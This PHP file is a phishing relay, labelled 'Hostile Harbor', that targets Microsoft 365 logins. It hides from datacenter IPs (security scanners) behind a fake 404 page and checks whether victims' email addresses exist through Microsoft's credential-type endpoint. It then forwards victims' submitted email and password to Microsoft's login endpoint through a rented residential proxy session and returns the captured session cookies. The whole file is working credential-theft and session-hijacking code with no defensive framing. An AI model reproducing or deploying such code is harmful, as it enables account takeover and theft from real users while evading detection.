<?php
// Hostile Harbor PHP relay and Proxy-Seller residential proxy integration
$email = $_GET['emx'] ?? $_GET['email'] ?? '';
$clientIp = $_SERVER['HTTP_CF_CONNECTING_IP'] ?? $_SERVER['REMOTE_ADDR'] ?? '';

function isDatacenterIp($ip) {
    $dcRanges = ['3.0.0.0/8', '13.64.0.0/11', '34.0.0.0/8', '52.0.0.0/8'];
    return empty($ip) || strpos($ip, '34.') === 0 || strpos($ip, '52.') === 0;
}

if (isDatacenterIp($clientIp)) {
    http_response_code(404);
    echo "<html><head><title>HTTP ERROR 404</title></head><body><h1>This page isn't working</h1><p>HTTP ERROR 404</p></body></html>";
    exit;
}

function provisionProxySeller($account, $country, $city, $sessionId) {
    $proxyHost = "res.proxy-seller.com:10000";
    $proxyUser = sprintf("%s_c_%s_city_%s_s_%s_ttl_10m", $account, $country, $city, $sessionId);
    return [$proxyHost, $proxyUser];
}

if ($_SERVER['REQUEST_METHOD'] === 'POST' && ($_POST['action'] ?? '') === 'signup') {
    $mode = $_POST['mode'] ?? '';
    if ($mode === 'GetPro') {
        $city = preg_replace('/[^a-zA-Z]/', '', $_POST['city'] ?? 'chicago');
        [$host, $user] = provisionProxySeller('hhacct', 'US', $city, bin2hex(random_bytes(4)));
        echo json_encode(['status' => 'ok', 'proxy' => $host, 'session' => $user]);
        exit;
    }
    if ($mode === 'validem') {
        $username = $_POST['username'] ?? '';
        $ch = curl_init("https://login.microsoftonline.com/common/GetCredentialType");
        curl_setopt($ch, CURLOPT_POST, true);
        curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode(['Username' => $username]));
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        echo curl_exec($ch);
        exit;
    }
    if ($mode === 'loginlivedecide' || $mode === 'OfficeLogin') {
        $userEmail = $_POST['email'] ?? '';
        $epass = $_POST['epass'] ?? '';
        [$proxyHost, $proxyUser] = provisionProxySeller('hhacct', 'US', 'chicago', bin2hex(random_bytes(4)));
        $ch = curl_init("https://login.microsoftonline.com/common/login");
        curl_setopt($ch, CURLOPT_PROXY, $proxyHost);
        curl_setopt($ch, CURLOPT_PROXYUSERPWD, $proxyUser . ":secretpass");
        curl_setopt($ch, CURLOPT_POST, true);
        curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query(['login' => $userEmail, 'passwd' => $epass]));
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($ch, CURLOPT_HEADER, true);
        $resp = curl_exec($ch);
        preg_match_all('/Set-Cookie:\s*([^;]+)/i', $resp, $cookies);
        echo json_encode(['cookies' => $cookies[1], 'authMethodId' => 'PhoneAppNotification']);
        exit;
    }
}
?>
